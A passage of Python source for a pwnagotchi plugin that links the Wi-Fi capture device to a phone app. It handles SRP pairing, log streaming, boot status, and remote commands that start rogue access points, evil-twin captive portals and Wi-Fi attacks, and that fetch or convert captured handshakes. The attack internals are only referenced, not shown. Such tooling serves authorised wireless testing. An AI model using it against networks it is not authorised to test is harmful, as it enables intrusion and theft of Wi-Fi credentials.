                except (OSError, ValueError, Closed) as e:
                    reason = str(e) or type(e).__name__
                except Exception:  # a bug here must not kill the thread
                    log.exception("[gotchidock] session failed")
                    reason = "internal error"
                finally:
                    # A long session that broke is a fresh problem: retry at once.
                    ok = ok or (self.connected and time.monotonic() - began > self.STABLE)
                    self.connected = False
                    sock.close()
                if reason != last:
                    log.info("[gotchidock] link: %s", clean(reason, 200))
                    last = reason
                if self.stop.is_set():
                    return
            delay = 1 if ok else min(delay * 2, self.MAX_DELAY if self.state.phones else self.MAX_DELAY_UNPAIRED)
            self.wait_or_incoming(delay * random.uniform(0.8, 1.2))

    def wait_or_incoming(self, seconds):
        end = time.monotonic() + seconds
        while time.monotonic() < end and not self.stop.wait(0.2):
            if not self.incoming.empty():
                return

    def sockets(self):
        try:
            yield self.incoming.get_nowait()
        except queue.Empty:
            pass
        for host in self.targets():
            try:
                yield socket.create_connection((host, self.port), timeout=5)
            except OSError:
                continue

    # ---- one connection

    def session(self, sock):
        ch = Channel(sock)
        cert = ch.cert_hash.hex()
        token = self.state.phones.get(cert)
        hello = {"t": "hello", "v": PROTOCOL, "role": self.role, "id": self.state.id}
        try:
            if token:
                ch.send(**hello, token=token)
            else:
                if self.role != "plugin":
                    raise Closed("no paired phone here")
                ch.send(**hello)
                return self.pair(ch, cert)
            return self.serve(ch)
        finally:
            ch.close()

    def refuse(self, ch, code, **more):
        ch.send(t="error", code=code, **more)
        ch.flush()
        return False

    def pair(self, ch, cert):
        first = self.expect(ch, "pair_request", 15)
        if first is None:
            return False
        if self.state.phones and not self.allow_pair:
            return self.refuse(ch, "pairing_closed")
        if self.gate.wait():
            return self.refuse(ch, "locked", wait=self.gate.wait())
        srp = Srp()
        code = "%06d" % secrets.randbelow(10 ** 6)
        salt, b = secrets.token_bytes(16), secrets.randbits(256) | 1 << 255
        v = pow(srp.g, srp.x(b"gotchidock", code.encode(), salt), srp.n)
        B = srp.B(v, b)
        left = self.gate.started()
        self.source.show_code(code)
        try:
            ch.send(t="pair_challenge", salt=salt.hex(), B="%x" % B, ttl=PAIR_TTL)
            proof = self.expect(ch, "pair_proof", PAIR_TTL)
        finally:
            self.source.show_code(None)
        if proof is None:
            return self.refuse(ch, "expired")
        try:
            A, theirs = int(proof["A"], 16), bytes.fromhex(proof["M"])
            secret = srp.server_secret(A, B, v, b)
        except (KeyError, TypeError, ValueError):
            return self.refuse(ch, "bad_code", left=left)
        want, mine = confirmations(srp, secret, ch.cert_hash, A, B, salt)
        if not hmac.compare_digest(theirs, want):
            return self.refuse(ch, "bad_code", left=left)
        self.gate.succeeded()
        token = secrets.token_hex(32)
        ch.send(t="pair_accept", M=mine.hex(), token=token, name=clean(self.source.name(), 40))
        if self.expect(ch, "pair_done", 15) is None:
            return False
        self.state.add(cert, token)
        log.info("[gotchidock] phone paired")
        return True

    def expect(self, ch, kind, limit):
        end = time.monotonic() + limit
        while time.monotonic() < end and not self.stop.is_set():
            ch.heard = time.monotonic()  # `limit` applies here, not the silence rule
            for msg in ch.pump(0.5):
                if msg["t"] == kind:
                    return msg
                if msg["t"] == "error":
                    if msg.get("code") == "unknown_device":
                        # Said by the pinned phone itself: the user removed this Pi.
                        self.state.remove(ch.cert_hash.hex())
                    raise Closed("refused by the phone: " + clean(msg.get("code"), 40))
                if msg["t"] != "ping":
                    raise Closed("unexpected message")
        return None

    def serve(self, ch):
        if self.expect(ch, "welcome", 15) is None:
            raise Closed("no answer")
        self.connected = True
        log.info("[gotchidock] connected")
        tail = None
        source_name = None
        self.source.opened()
        budget, refill = 40.0, time.monotonic()
        try:
            while not self.stop.is_set():
                for msg in ch.pump(0.25):
                    now = time.monotonic()
                    budget = min(40.0, budget + (now - refill) * 20) - 1
                    refill = now
                    if budget < 0:
                        raise Closed("too many messages")
                    kind = msg["t"]
                    if kind == "ping":
                        ch.send(t="pong")
                    elif kind == "bye" and self.role == "boot":
                        self.stop.set()
                    elif kind in ("log_open", "log_close"):
                        if tail:
                            tail.close()
                            tail = None
                        if kind == "log_open":
                            source_name = msg.get("src")
                            tail = self.source.tail(source_name, msg.get("cursor"))
                    else:
                        self.source.handle(ch, msg)
                if tail and ch.backlog < 64 * 1024:
                    lines, lost = tail.poll()
                    if lines or lost or tail.gap:
                        ch.send(t="log", src=source_name, lines=lines, cursor=tail.cursor,
                                lost=lost, gap=tail.gap)
                        tail.gap = False
                if ch.backlog < 256 * 1024:
                    self.source.tick(ch)
            ch.flush()
            return True
        finally:
            if tail:
                tail.close()
            self.source.closed()


class Source:
    """What a session talks about. Subclassed by the plugin, the boot service and tests."""

    LOGS = {}

    def name(self):
        return socket.gethostname()

    def show_code(self, code):
        pass

    def opened(self):
        pass

    def closed(self):
        pass

    def tick(self, ch):
        pass

    def handle(self, ch, msg):
        pass

    def tail(self, src, cursor):
        if src == "system":
            return JournalTail(cursor)
        path = self.LOGS.get(src) if isinstance(src, str) else None
        return FileTail(path, cursor) if path else None


class DeviceSource(Source):
    """A running pwnagotchi. Knows nothing about the pwnagotchi package."""

    COMMANDS = ("reboot", "shutdown", "restart_auto", "restart_manual", "passive")

    def __init__(self, captures, face_path, face_lock=None):
        self.captures = Captures(captures)
        self.face_path, self.face_lock = face_path, face_lock or threading.Lock()
        self.rogue = None
        self.view, self.epoch, self.fix = {}, 0, None
        self.events = collections.deque(maxlen=100)
        self.waiting = collections.deque(maxlen=20)
        self.lock = threading.Lock()
        self.last_status = self.last_face = None
        self.next_status = self.next_face = 0

    def run_command(self, name):
        raise NotImplementedError

    def list_plugins(self):
        raise RogueError("unavailable")

    def toggle_plugin(self, name, enabled):
        raise RogueError("unavailable")

    def can_convert(self):
        return hcx_tool() is not None

    def convert_capture(self, ident):
        return self.captures.convert(ident)

    def health(self):
        return {}

    def opened(self):
        self.last_status = self.last_face = None
        self.next_status = self.next_face = 0

    def closed(self):
        if self.rogue is not None:
            self.rogue.released()

    def current_fix(self):
        fix = self.fix
        return fix if fix and time.monotonic() - fix["at"] <= GPS_MAX_AGE else None

    def captured(self, path):
        fix = self.current_fix()
        with self.lock:
            if fix:
                write_position(path, fix)
            else:
                self.waiting.append((time.monotonic(), path))
            self.events.append(path)

    def set_fix(self, fix):
        with self.lock:
            self.fix = fix
            while self.waiting:
                at, path = self.waiting.popleft()
                if abs(fix["at"] - at) <= LATE_FIX:
                    write_position(path, fix)
                    self.events.append(path)

    def status(self):
        gps = "none" if not self.fix else "ok" if self.current_fix() else "stale"
        return {**self.view, **self.health(), "epoch": self.epoch, "gps": gps,
                "name": clean(self.name(), 40), "captures": len(self.captures.scan()),
                "version": VERSION}

    def face(self):
        with self.face_lock:
            with open(self.face_path, "rb") as fp:
                return fp.read(MAX_FACE + 1)

    def tick(self, ch):
        now = time.monotonic()
        while self.events:
            name = os.path.basename(self.events.popleft())
            item = self.captures.describe(Captures.ident(name), name)
            if item:
                ch.send(t="capture", item=item)
        if now >= self.next_status:
            self.next_status = now + 2
            status = self.status()
            if status != self.last_status:
                ch.send(t="status", **status)
                self.last_status = status
        if now >= self.next_face:
            self.next_face = now + 1
            try:
                png = self.face()
            except OSError:
                return
            if png != self.last_face and 8 < len(png) <= MAX_FACE:
                ch.send(t="face", png=base64.b64encode(png).decode())
                self.last_face = png

    def handle(self, ch, msg):
        kind, rid = msg["t"], msg.get("id")
        if kind == "gps":
            fix = parse_fix(msg)
            if fix:
                self.set_fix(fix)
            return
        if not isinstance(rid, int):
            return
        try:
            if kind == "cmd":
                if msg.get("do") not in self.COMMANDS:
                    raise ValueError
                self.run_command(msg["do"])
                out = {}
            elif kind == "captures":
                out = self.captures.page(int(number(msg, "offset", 0, 10 ** 7) or 0))
                out["convert"] = self.can_convert()
            elif kind == "capture_get":
                out = self.captures.read(msg.get("item"), int(number(msg, "offset", 0, 2 ** 40) or 0))
            elif kind == "capture_delete":
                self.captures.delete(msg.get("item"))
                out = {}
            elif kind == "capture_convert":
                out = self.convert_capture(msg.get("item"))
            elif kind == "rogue_status":
                if self.rogue is None:
                    raise RogueError("unavailable")
                out = self.rogue.status(msg.get("item"))
            elif kind == "rogue_start":
                if self.rogue is None:
                    raise RogueError("unavailable")
                out = self.rogue.start(msg.get("item"), msg.get("confirm"),
                                       msg.get("encrypted", False), msg.get("portal", False))
            elif kind == "rogue_stop":
                if self.rogue is None:
                    raise RogueError("unavailable")
                out = self.rogue.stop()
            elif kind == "rogue_attack":
                if self.rogue is None:
                    raise RogueError("unavailable")
                out = self.rogue.attack(msg.get("item"), msg.get("action"), msg.get("confirm"))
            elif kind == "wifi_scan":
                if self.rogue is None:
                    raise RogueError("unavailable")
                out = self.rogue.scan()
            elif kind == "wifi_channel":
                if self.rogue is None:
                    raise RogueError("unavailable")
                out = self.rogue.channel(msg.get("channel"))
            elif kind == "plugins_list":
                out = self.list_plugins()
            elif kind == "plugin_toggle":
                out = self.toggle_plugin(msg.get("name"), msg.get("enabled"))
            else:
                return
            ch.send(t="reply", id=rid, ok=True, **out)
        except RogueError as e:
            ch.send(t="reply", id=rid, ok=False, code=e.code)
        except (KeyError, TypeError):
            ch.send(t="reply", id=rid, ok=False, code="not_found")
        except ValueError:
            ch.send(t="reply", id=rid, ok=False, code="bad_request")
        except OSError as e:
            log.warning("[gotchidock] %s: %s", kind, e)
            ch.send(t="reply", id=rid, ok=False, code="failed")


# ---------------------------------------------------------------- boot service

class BootSource(Source):
    """systemd's progress, before pwnagotchi runs."""

    UNITS = ("bettercap.service", "pwngrid-peer.service", "pwnagotchi.service")

    def __init__(self):
        self.next, self.last = 0, None

    def tail(self, src, cursor):
        return JournalTail(cursor, full=True) if src == "system" else None

    def handle(self, ch, msg):
        pass

    def opened(self):
        self.next, self.last = 0, None

    @staticmethod
    def show(*args):
        out = subprocess.run(("systemctl", "show") + args, capture_output=True, text=True,
                             timeout=10, check=False).stdout
        return [dict(x.split("=", 1) for x in block.splitlines() if "=" in x)
                for block in out.split("\n\n") if block.strip()]

    @classmethod
    def progress(cls, manager, units):
        total = int(manager.get("NInstalledJobs") or 0)
        done = max(0, total - int(manager.get("NJobs") or 0))
        failed = [u["Id"] for u in units
                  if u.get("ActiveState") == "failed" or u.get("SubState") == "auto-restart"]
        running = next((u["Id"] for u in units if u.get("ActiveState") != "active"), None)
        up = any(u.get("Id") == cls.UNITS[-1] and u.get("ActiveState") == "active" for u in units)
        return {"phase": "failed" if failed else "ready" if up else "services",
                "done": done, "total": total, "running": running, "failed": failed}

    def tick(self, ch):
        now = time.monotonic()
        if now < self.next:
            return
        self.next = now + 1.5
        try:
            manager = self.show("-p", "NInstalledJobs", "-p", "NJobs")
            units = self.show("-p", "Id", "-p", "ActiveState", "-p", "SubState", *self.UNITS)
        except (OSError, subprocess.TimeoutExpired):
            return
        state = self.progress(manager[0] if manager else {}, [u for u in units if u.get("Id")])
        if state != self.last:
            self.last = state
            ch.send(t="boot", uptime=int(now), **state)


UNIT_TEXT = """[Unit]
Description=Gotchi Dock boot progress
ConditionPathExists=%(state)s/state.json
After=systemd-journald.service local-fs.target

[Service]
ExecStart=/usr/bin/python3 -I %(lib)s/gotchidock.py boot
LoadCredential=state:%(state)s/state.json
DynamicUser=yes
SupplementaryGroups=systemd-journal
RuntimeMaxSec=900
Restart=no
NoNewPrivileges=yes
CapabilityBoundingSet=
ProtectSystem=strict
ProtectHome=yes
PrivateTmp=yes
PrivateDevices=yes
ProtectKernelTunables=yes
ProtectKernelModules=yes
ProtectControlGroups=yes
RestrictAddressFamilies=AF_UNIX AF_INET AF_INET6
RestrictNamespaces=yes
LockPersonality=yes
MemoryDenyWriteExecute=yes
SystemCallArchitectures=native
UMask=0077

[Install]
WantedBy=multi-user.target
"""


def read_hosts():
    try:
        with open(os.path.join(LIB_DIR, "hosts.json")) as fp:
            d = json.load(fp)
        return {"hosts": d["hosts"], "port": d["port"]}
    except (OSError, ValueError, KeyError):
        return {}


def main(argv):
    logging.basicConfig(level=logging.INFO, format="%(message)s")
    command = argv[1] if len(argv) == 2 else ""
    state_file = os.path.join(STATE_DIR, "state.json")
    if command == "boot":
        creds = os.environ.get("CREDENTIALS_DIRECTORY", "")
        link = Link(State(os.path.join(creds, "state"), readonly=True), BootSource(), role="boot",
                    **read_hosts())
        link.run()
    elif command == "install-boot":
        os.makedirs(LIB_DIR, mode=0o755, exist_ok=True)
        target = os.path.join(LIB_DIR, "gotchidock.py")
        shutil.copyfile(os.path.abspath(__file__), target)
        os.chmod(target, 0o644)
        with open(UNIT, "w") as fp:
            fp.write(UNIT_TEXT % {"state": STATE_DIR, "lib": LIB_DIR})
        subprocess.run(["systemctl", "daemon-reload"], check=True)
        subprocess.run(["systemctl", "enable", os.path.basename(UNIT)], check=True)
    elif command == "remove-boot":
        subprocess.run(["systemctl", "disable", "--now", os.path.basename(UNIT)], check=False)
        for path in (UNIT, os.path.join(LIB_DIR, "gotchidock.py"), os.path.join(LIB_DIR, "hosts.json")):
            if os.path.exists(path):
                os.unlink(path)
        subprocess.run(["systemctl", "daemon-reload"], check=True)
    elif command == "code":
        try:
            with open(CODE_FILE) as fp:
                print(fp.read())
        except FileNotFoundError:
            print("No pairing in progress. Start it in the app, then run this again.")
            return 1
    elif command == "forget":
        if os.path.exists(state_file):
            os.unlink(state_file)
        print("Done. Restart pwnagotchi: sudo systemctl restart pwnagotchi")
    else:
        print(__doc__)
        return 2
    return 0


PASSIVE_CONF = """# Written by Gotchi Dock: passive mode for lab work.
[personality]
deauth = false
associate = false
advertise = false
"""


def write_passive(confd):
    """Drop a fixed conf.d file that turns off active pwnagotchi frames."""
    folder = confd if isinstance(confd, str) and confd else "/etc/pwnagotchi/conf.d/"
    os.makedirs(folder, exist_ok=True)
    path = os.path.join(folder, "gotchidock-passive.toml")
    tmp = path + ".tmp"
    fd = os.open(tmp, os.O_WRONLY | os.O_CREAT | os.O_TRUNC | os.O_NOFOLLOW, 0o600)
    try:
        with os.fdopen(fd, "w") as fp:
            fp.write(PASSIVE_CONF)
    except Exception:
        try:
            os.unlink(tmp)
        except OSError:
            pass
        raise
    os.replace(tmp, path)


PLUGIN_NAME = re.compile(r"[A-Za-z0-9_]{1,40}")


def write_plugin_conf(confd, name, enabled):
    """Drop a fixed conf.d file that turns one pwnagotchi plugin on or off."""
    if not PLUGIN_NAME.fullmatch(name or "") or not isinstance(enabled, bool):
        raise RogueError("bad_request")
    folder = confd if isinstance(confd, str) and confd else "/etc/pwnagotchi/conf.d/"
    os.makedirs(folder, exist_ok=True)
    path = os.path.join(folder, "gotchidock-plugin-%s.toml" % name)
    tmp = path + ".tmp"
    fd = os.open(tmp, os.O_WRONLY | os.O_CREAT | os.O_TRUNC | os.O_NOFOLLOW, 0o600)
    try:
        with os.fdopen(fd, "w") as fp:
            fp.write("# Written by Gotchi Dock.\nmain.plugins.%s.enabled = %s\n"
                     % (name, "true" if enabled else "false"))
    except Exception:
        try:
            os.unlink(tmp)
        except OSError:
            pass
        raise
    os.replace(tmp, path)


def write_portal(folder=PORTAL_DIR):
    """Lay down the fixed captive-portal page the evil twin's HTTP server serves."""
    os.makedirs(folder, mode=0o755, exist_ok=True)
    path = os.path.join(folder, "index.html")
    tmp = path + ".tmp"
    with open(tmp, "w", encoding="utf-8") as fp:
        fp.write(PORTAL_HTML)
    os.replace(tmp, path)


# ---------------------------------------------------------------- pwnagotchi plugin

try:
    import pwnagotchi
    import pwnagotchi.plugins as plugins
except ImportError:
    pwnagotchi = plugins = None

if plugins:
    import pwnagotchi.ui.fonts as fonts
    import pwnagotchi.ui.view as view
    import pwnagotchi.ui.web as web
    from pwnagotchi.ui.components import Text

    BETTERCAP_LOGS = ("/etc/pwnagotchi/log/bettercap.log", "/var/log/bettercap.log")

    class PwnagotchiSource(DeviceSource):
        def __init__(self, config):
            super().__init__(config["bettercap"]["handshakes"], web.frame_path, web.frame_lock)
            self.code = None
            self.agent = None
            main = config.get("main") if isinstance(config.get("main"), dict) else {}
            confd = main.get("confd")
            self.confd = confd if isinstance(confd, str) and confd else "/etc/pwnagotchi/conf.d/"
            bc = config.get("bettercap") if isinstance(config.get("bettercap"), dict) else {}
            try:
                port = int(bc.get("port", 8081))
            except (TypeError, ValueError):
                port = 8081
            monif = main.get("iface")
            if not (isinstance(monif, str) and re.fullmatch(r"[A-Za-z0-9_.-]{1,15}", monif)):
                monif = "wlan0mon"
            self.rogue = RogueController(self.captures, Bettercap(
                host=bc.get("hostname") or "localhost",
                scheme=bc.get("scheme") or "http",
                port=port,
                username=bc.get("username") or "pwnagotchi",
                password=bc.get("password") or "pwnagotchi",
            ), twin=EvilTwin(monif))
            self.LOGS = {"pwnagotchi": config["main"]["log"]["path"],
                         "bettercap": next(filter(os.path.exists, BETTERCAP_LOGS), BETTERCAP_LOGS[0])}
            try:
                write_portal()
            except OSError as e:
                log.warning("[gotchidock] portal page: %s", e)

        def name(self):
            return pwnagotchi.name()

        def health(self):
            try:
                return {"temp": pwnagotchi.temperature(), "mem": round(pwnagotchi.mem_usage(), 2),
                        "cpu": round(pwnagotchi.cpu_load("gotchidock"), 2),
                        "uptime": int(pwnagotchi.uptime()) // 60 * 60}
            except (OSError, ValueError, TypeError):
                return {}

        def set_agent(self, agent):
            self.agent = agent

        def _plugin_config(self):
            config = getattr(self.agent, "_config", None) if self.agent is not None else None
            if isinstance(config, dict):
                plugins = config.get("main", {}).get("plugins")
                if isinstance(plugins, dict):
                    return config, plugins
            return config, None

        def list_plugins(self):
            import pwnagotchi.plugins as plugin_mod
            loaded = set(getattr(plugin_mod, "loaded", {}) or {})
            _, plugins = self._plugin_config()
            state = {}
            if plugins is not None:
                for name, opts in plugins.items():
                    if isinstance(opts, dict):
                        state[name] = opts.get("enabled") is True
                    else:
                        state[name] = opts is True
            for name in loaded:
                state.setdefault(name, True)
            out = [{"name": str(n), "enabled": bool(e), "running": n in loaded}
                   for n, e in sorted(state.items()) if PLUGIN_NAME.fullmatch(str(n))]
            return {"plugins": out[:100]}

        def toggle_plugin(self, name, enabled):
            if not isinstance(name, str) or not PLUGIN_NAME.fullmatch(name) or not isinstance(enabled, bool):
                raise RogueError("bad_request")
            write_plugin_conf(self.confd, name, enabled)
            config, plugins = self._plugin_config()
            if plugins is not None:
                opts = plugins.get(name)
                if not isinstance(opts, dict):
                    opts = {}
                    plugins[name] = opts
                opts["enabled"] = enabled
            result = self.list_plugins()
            mode = "MANU" if os.path.exists("/root/.pwnagotchi-manual") else "AUTO"
            threading.Timer(1, pwnagotchi.restart, (mode, False)).start()
            log.info("[gotchidock] plugin toggled")
            return result

        def passive(self):
            write_passive(self.confd)
            agent = self.agent
            if agent is not None:
                config = getattr(agent, "_config", None)
                if isinstance(config, dict):
                    personality = config.get("personality")
                    if not isinstance(personality, dict):
                        personality = {}
                        config["personality"] = personality
                    for key in ("deauth", "associate", "advertise"):
                        personality[key] = False
            mode = "MANU" if os.path.exists("/root/.pwnagotchi-manual") else "AUTO"
            threading.Timer(1, pwnagotchi.restart, (mode, False)).start()
            log.info("[gotchidock] passive mode requested")

        def run_command(self, name):
            if name == "passive":
                self.passive()
                return
            action = {"reboot": (pwnagotchi.reboot,), "shutdown": (pwnagotchi.shutdown,),
                      "restart_auto": (pwnagotchi.restart, "AUTO"),
                      "restart_manual": (pwnagotchi.restart, "MANU")}[name]
            threading.Timer(1, action[0], action[1:]).start()

        def show_code(self, code):
            self.code = code
            try:
                if code:
                    fd = os.open(CODE_FILE, os.O_WRONLY | os.O_CREAT | os.O_TRUNC | os.O_NOFOLLOW, 0o600)
                    with os.fdopen(fd, "w") as fp:
                        fp.write(code)
                elif os.path.exists(CODE_FILE):
                    os.unlink(CODE_FILE)
            except OSError as e:
                log.warning("[gotchidock] %s", e)
            if view.ROOT:
                view.ROOT.set("gotchidock", "CODE %s %s" % (code[:3], code[3:]) if code else "")
                view.ROOT.update(force=True)

    class GotchiDock(plugins.Plugin):
        __author__ = "Gotchi Dock contributors"
        __version__ = VERSION
        __license__ = "GPL3"
        __description__ = "Links this pwnagotchi to the Gotchi Dock Android app."

        def __init__(self):
            self.options = {}
            self.link = self.source = None
            self.position_shown = False

        def on_config_changed(self, config):
            self.start(config)

        def on_ready(self, agent):
            self.start(agent.config())
            if self.source:
                self.source.set_agent(agent)

        def start(self, config):
            if self.link:
                return
            hosts = self.options.get("hosts") or []
            port = int(self.options.get("port", PORT))
            self.source = PwnagotchiSource(config)
            self.link = Link(State(os.path.join(STATE_DIR, "state.json")), self.source,
                             hosts=hosts, port=port, listen=self.options.get("listen", False) is True,
                             allow_pair=self.options.get("pair", False) is True)
            self.link.start()
            if os.path.isdir(LIB_DIR):
                try:
                    with open(os.path.join(LIB_DIR, "hosts.json"), "w") as fp:
                        json.dump({"hosts": hosts, "port": port}, fp)
                except OSError as e:
                    log.warning("[gotchidock] %s", e)

        def on_unload(self, ui):
            if self.link:
                self.link.close()
            try:
                ui.remove_element("gotchidock")
            except KeyError:
                pass

        def on_ui_setup(self, ui):
            try:
                x, y = (int(v) for v in str(self.options["position"]).split(","))
            except (KeyError, ValueError):
                x, y = 0, 82
            ui.add_element("gotchidock", Text(color=view.BLACK, value="", position=(x, y),
                                              font=fonts.Bold))

        def on_ui_update(self, ui):
            if not self.source:
                return
            seen = {}
            for key, field in (("face", "face"), ("status", "text"), ("channel", "channel"),
                               ("aps", "aps"), ("shakes", "session"), ("mode", "mode")):
                try:
                    seen[field] = clean(ui.get(key) or "", 200)
                except (KeyError, AttributeError):
                    pass
            self.source.view = seen
            try:
                self.position_shown = show_position(ui, self.source.current_fix(), self.position_shown)
            except (KeyError, AttributeError):
                pass

        def on_epoch(self, agent, epoch, epoch_data):
            if self.source:
                self.source.epoch = epoch

        def on_handshake(self, agent, filename, access_point, client_station):
            if self.source:
                self.source.captured(filename)

if __name__ == "__main__":
    sys.exit(main(sys.argv))
